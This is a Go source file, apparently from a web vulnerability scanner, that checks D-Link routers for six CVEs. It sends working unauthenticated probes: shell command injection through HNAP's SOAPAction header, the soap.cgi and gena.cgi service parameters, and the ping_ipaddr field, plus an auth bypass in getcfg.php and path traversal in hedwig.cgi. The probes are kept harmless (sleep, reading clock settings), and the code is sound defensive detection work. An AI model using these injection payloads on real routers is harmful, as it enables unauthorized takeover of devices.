package apps

import (
	"bytes"
	"context"
	"fmt"
	"net"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(DLinkRouter{}) }

const (
	ruleDLinkHNAP = "app.dlink.cve-2015-2051"
	ruleDLinkSOAP = "app.dlink.cve-2018-6530"
	ruleDLinkGENA = "app.dlink.cve-2019-17621"
	// CVE-2021-40655 and CVE-2024-0769.
	ruleDLinkGetcfg = "app.dlink.cve-2021-40655"
	ruleDLinkHedwig = "app.dlink.cve-2024-0769"
	ruleDLinkPing   = "app.dlink.cve-2019-16920"
	// dlinkUPnPPort is where these routers serve UPnP's SOAP and events.
	dlinkUPnPPort = "49152"
	hnapAction    = "http://purenetworks.com/HNAP1/GetDeviceSettings"
	wanIPAction   = `"urn:schemas-upnp-org:service:WANIPConnection:1#GetStatusInfo"`
)

// dlinkServer is the Server header of D-Link's DIR routers, with the
// model: "Linux, HTTP/1.1, DIR-645 Ver 1.04", and "Linux, UPnP/1.0, ..." on
// the UPnP port.
var dlinkServer = regexp.MustCompile(`^Linux, (?:HTTP|UPnP)/1\.[01], ([A-Z]+-[0-9A-Z]+)`)

// dlinkPage matches a page of a D-Link device, or one that calls HNAP.
var dlinkPage = regexp.MustCompile(`(?i)<title>\s*D-Link|/HNAP1|support\.dlink\.com|www\.dlink\.com`)

// DLinkRouter checks D-Link's DIR routers for commands run before any
// sign-in, each asked to sleep and timed:
//
//   - CVE-2015-2051: HNAP (/HNAP1/) puts the action named in the SOAPAction
//     header in a shell command, and skips the sign-in for an action that
//     starts as GetDeviceSettings does. `sleep n` after it is the probe.
//     Asked wherever a page names D-Link or HNAP (some models' servers
//     don't name themselves).
//
//   - CVE-2018-6530: soap.cgi, on the UPnP port, puts the service in its
//     query in the shell command that removes its temporary script. The
//     query isn't decoded, so the command's space is ${IFS}.
//
//   - CVE-2019-17621: gena.cgi, on the UPnP port too, puts the service of a
//     SUBSCRIBE in a shell command. The subscription lasts a second, and
//     would notify the device itself.
//
//   - CVE-2021-40655: getcfg.php reads who's signed in from the request's
//     own fields: a newline and AUTHORIZED_GROUP=1 after the service's name
//     is an administrator. The probe reads the clock's settings (exploits
//     read the password), refused when asked for plainly.
//
//   - CVE-2024-0769: hedwig.cgi loads the service named in its XML, however
//     far "../" climbs, and answers what it writes. The probe loads
//     getcfg's clock settings, and a file that doesn't exist as a control.
//
//   - CVE-2019-16920 (DIR-652, DIR-655, DIR-866L, DHP-1565 and others, from
//     another maker's code): apply_sec.cgi needs no sign-in, and its
//     ping_test puts the address in a shell command: see dlinkPing.
//
// The UPnP port (49152) is asked on the target's host when the web
// interface is the target; it's often reachable only from inside.
// Validated on the DIR-645 1.04B12 and 1.05B01 (which fixes HNAP) and the
// DIR-868L 1.12B04, and the last on the DIR-866L 1.03B04, in
// test/labs/firmware.
type DLinkRouter struct {
	// UPnPPort is the UPnP server's port (default 49152).
	UPnPPort string
}

func (DLinkRouter) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.dlink-router",
		Name: "D-Link router command injection and settings disclosure (CVE-2015-2051, CVE-2018-6530, CVE-2019-16920, CVE-2019-17621, CVE-2021-40655, CVE-2024-0769)",
		Description: "On D-Link routers, puts a sleep in HNAP's SOAPAction header and in the service of the UPnP " +
			"port's soap.cgi and gena.cgi, timed, has the ping test compare a sum with right and wrong answers, and reads the clock's settings from getcfg.php and hedwig.cgi without " +
			"signing in. No password is read.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "dlink", "device", "cmdi", "rce", "disclosure"},
		Rules:         []string{ruleDLinkHNAP, ruleDLinkSOAP, ruleDLinkPing, ruleDLinkGENA, ruleDLinkGetcfg, ruleDLinkHedwig},
	}
}

func (c DLinkRouter) Run(ctx context.Context, env *engine.Env) error {
	model, dlink := pageHeader(env, "Server", dlinkServer)
	named := false
	for _, ex := range pages(env) {
		named = named || dlinkPage.Match(ex.Body)
	}
	if dlink || named {
		dlinkHNAP(ctx, env)
		dlinkGetcfg(ctx, env)
		dlinkHedwig(ctx, env)
		dlinkPing(ctx, env)
	}
	if !dlink {
		return nil
	}
	origins := []string{env.Target.Scheme + "://" + env.Target.Host}
	port := c.UPnPPort
	if port == "" {
		port = dlinkUPnPPort
	}
	if upnp := "http://" + net.JoinHostPort(env.Target.Hostname(), port); env.Target.Port() != port && dlinkUPnP(ctx, env, upnp) {
		origins = append(origins, upnp)
	}
	for _, origin := range origins {
		if err := ctx.Err(); err != nil {
			return err
		}
		soap := dlinkSOAP(ctx, env, origin, model)
		if dlinkGENA(ctx, env, origin, model) || soap {
			return nil
		}
	}
	return nil
}

// dlinkUPnP reports whether a D-Link's UPnP server answers at origin:
// another program may have the port (macOS's rapportd does, and holds a
// request until it times out).
func dlinkUPnP(ctx context.Context, env *engine.Env, origin string) bool {
	ctx, cancel := context.WithTimeout(ctx, 5*time.Second)
	defer cancel()
	ex, err := env.HTTP.Get(ctx, origin+"/")
	return err == nil && dlinkServer.MatchString(ex.Response.Header.Get("Server"))
}

// dlinkHNAP looks for HNAP's answer to anyone, then times the header.
func dlinkHNAP(ctx context.Context, env *engine.Env) {
	hnap := env.Target.ResolveReference(&url.URL{Path: "/HNAP1/"}).String()
	info, err := env.HTTP.Get(ctx, hnap)
	if err != nil || info.Response.StatusCode != http.StatusOK || !bytes.Contains(info.Body, []byte("purenetworks.com/HNAP1")) {
		return
	}
	action := func(secs int) string { return `"` + hnapAction + "/`sleep " + strconv.Itoa(secs) + "`\"" }
	res, ex := sleptFor(ctx, env, func(ctx context.Context, secs int) (*http.Request, error) {
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, hnap, strings.NewReader("<x/>"))
		if err != nil {
			return nil, err
		}
		req.Header.Set("Content-Type", "text/xml")
		req.Header.Set("SOAPAction", action(secs))
		return req, nil
	})
	if res == nil {
		return
	}
	data := map[string]string{}
	for _, tag := range []string{"VendorName", "ModelName", "FirmwareVersion"} {
		if m := regexp.MustCompile(`<` + tag + `>([^<]{1,80})<`).FindSubmatch(info.Body); m != nil {
			data[tag] = string(m[1])
		}
	}
	emitSlept(env, ruleDLinkHNAP, "HNAP's SOAPAction header", "SOAPAction: "+action(res.Seconds),
		finding.Location{URL: hnap, Method: http.MethodPost, Parameter: "SOAPAction", ParameterIn: "header"}, res, ex, data)
}

func dlinkSOAP(ctx context.Context, env *engine.Env, origin, model string) bool {
	service := func(secs int) string { return "WANIPConn1;sleep${IFS}" + strconv.Itoa(secs) + ";" }
	res, ex := sleptFor(ctx, env, func(ctx context.Context, secs int) (*http.Request, error) {
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, origin+"/", strings.NewReader(
			`<?xml version="1.0"?><s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body>`+
				`<u:GetStatusInfo xmlns:u="urn:schemas-upnp-org:service:WANIPConnection:1"/></s:Body></s:Envelope>`))
		if err != nil {
			return nil, err
		}
		req.URL.Opaque = "/soap.cgi?service=" + service(secs) // as written: it isn't decoded
		req.Header.Set("Content-Type", "text/xml")
		req.Header.Set("SOAPAction", wanIPAction)
		return req, nil
	})
	if res == nil {
		return false
	}
	emitSlept(env, ruleDLinkSOAP, "soap.cgi's service", service(res.Seconds),
		finding.Location{URL: origin + "/soap.cgi", Method: http.MethodPost, Parameter: "service", ParameterIn: "query"},
		res, ex, map[string]string{"model": model})
	return true
}

func dlinkGENA(ctx context.Context, env *engine.Env, origin, model string) bool {
	service := func(secs int) string { return "`sleep${IFS}" + strconv.Itoa(secs) + "`" }
	res, ex := sleptFor(ctx, env, func(ctx context.Context, secs int) (*http.Request, error) {
		req, err := http.NewRequestWithContext(ctx, "SUBSCRIBE", origin+"/", nil)
		if err != nil {
			return nil, err
		}
		req.URL.Opaque = "/gena.cgi?service=" + service(secs)
		req.Header.Set("Callback", "<http://127.0.0.1:9/>")
		req.Header.Set("NT", "upnp:event")
		req.Header.Set("Timeout", "Second-1")
		return req, nil
	})
	if res == nil {
		return false
	}
	emitSlept(env, ruleDLinkGENA, "the service of a UPnP subscription", service(res.Seconds),
		finding.Location{URL: origin + "/gena.cgi", Method: "SUBSCRIBE", Parameter: "service", ParameterIn: "query"},
		res, ex, map[string]string{"model": model})
	return true
}

// dlinkTime is the clock's settings, as getcfg writes them.
var dlinkTime = regexp.MustCompile(`<timezone>[0-9]+</timezone>`)

func dlinkPost(ctx context.Context, env *engine.Env, page, ctype, body string) *httpx.Exchange {
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, env.Target.ResolveReference(&url.URL{Path: page}).String(), strings.NewReader(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", ctype)
	if page == "/hedwig.cgi" {
		req.Header.Set("Cookie", "uid=yawast") // any session's name does
	}
	ex, err := env.HTTP.Do(req)
	if err != nil || ex.Response.StatusCode != http.StatusOK {
		return nil
	}
	return ex
}

func dlinkGetcfg(ctx context.Context, env *engine.Env) {
	const page, form = "/getcfg.php", "application/x-www-form-urlencoded"
	plain := dlinkPost(ctx, env, page, form, "SERVICES=DEVICE.TIME")
	if plain == nil || !bytes.Contains(plain.Body, []byte("Not authorized")) {
		return
	}
	const probe = "SERVICES=DEVICE.TIME%0aAUTHORIZED_GROUP=1"
	ex := dlinkPost(ctx, env, page, form, probe)
	if ex == nil {
		return
	}
	m := dlinkTime.Find(ex.Body)
	if m == nil {
		return
	}
	ev := ex.Evidence()
	ev.Payload, ev.Highlight = probe, string(m)
	ev.Data = map[string]string{"shown": "getcfg.php refused the clock's settings (Not authorized), and answered them with " +
		"AUTHORIZED_GROUP=1 after a newline; DEVICE.ACCOUNT, which holds the administrator's password, wasn't asked for"}
	env.Emit(finding.Finding{RuleID: ruleDLinkGetcfg, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: ex.Request.URL.String(), Method: http.MethodPost, Parameter: "SERVICES", ParameterIn: "body"}, Evidence: ev})
}

func dlinkHedwig(ctx context.Context, env *engine.Env) {
	load := func(service string) *httpx.Exchange {
		return dlinkPost(ctx, env, "/hedwig.cgi", "text/xml", `<?xml version="1.0" encoding="utf-8"?><postxml><module><service>`+
			service+`</service></module></postxml>`)
	}
	const probe = "../../../htdocs/webinc/getcfg/DEVICE.TIME.xml"
	ex := load(probe)
	if ex == nil {
		return
	}
	m := dlinkTime.Find(ex.Body)
	if m == nil {
		return
	}
	control := load("../../../htdocs/webinc/getcfg/" + inject.Letters(8) + ".xml")
	if control == nil || dlinkTime.Match(control.Body) {
		return
	}
	ev := ex.Evidence()
	ev.Payload, ev.Highlight = probe, string(m)
	ev.Data = map[string]string{"shown": "hedwig.cgi loaded another directory's file, and answered the clock's settings it writes, without a sign-in; " +
		"a file that doesn't exist answered none. DEVICE.ACCOUNT, which holds the administrator's password, wasn't asked for"}
	env.Emit(finding.Finding{RuleID: ruleDLinkHedwig, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: ex.Request.URL.String(), Method: http.MethodPost, Parameter: "service", ParameterIn: "body"}, Evidence: ev})
}

// dlinkPing has the ping test's shell compare a sum with the right answer
// and with a wrong one, twice, and ping the router itself when they match.
// The router's own ping is silenced, so the page's "is alive" is the second
// one's. (The page waits for six seconds at most, looking once a second,
// which leaves a timed probe too little.)
func dlinkPing(ctx context.Context, env *engine.Env) {
	page := env.Target.ResolveReference(&url.URL{Path: "/apply_sec.cgi"}).String()
	try := func(right bool) (string, *httpx.Exchange) {
		// Longer, and the router's buffer cuts it.
		x, y := inject.Number(10000, 49999), inject.Number(10000, 49999)
		sum := x + y
		if !right {
			sum += inject.Number(1, 9)
		}
		address := fmt.Sprintf("127.0.0.1 >/dev/null\n[ $((%d+%d)) = %d ]&&ping -c 1 127.0.0.1", x, y, sum)
		return address, dlinkPost(ctx, env, "/apply_sec.cgi", "application/x-www-form-urlencoded", url.Values{
			"html_response_page": {"tools_vct.asp"}, "action": {"ping_test"}, "ping_ipaddr": {address}}.Encode())
	}
	const alive, silent = "127.0.0.1 is alive", "No response from host"
	var payload string
	var shown *httpx.Exchange
	for _, right := range []bool{true, false, true, false} {
		address, ex := try(right)
		if ex == nil || bytes.Contains(ex.Body, []byte(alive)) != right || bytes.Contains(ex.Body, []byte(silent)) == right {
			return
		}
		if right {
			payload, shown = address, ex
		}
	}
	ev := shown.Evidence()
	ev.Payload, ev.Highlight = payload, alive
	ev.Data = map[string]string{"shown": "the ping test answered \"is alive\" when the sum in its address was right, and \"No response from host\" " +
		"when it was wrong, twice each: a shell added the numbers. The router pinged only itself"}
	env.Emit(finding.Finding{RuleID: ruleDLinkPing, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: page, Method: http.MethodPost, Parameter: "ping_ipaddr", ParameterIn: "body"}, Evidence: ev})
}
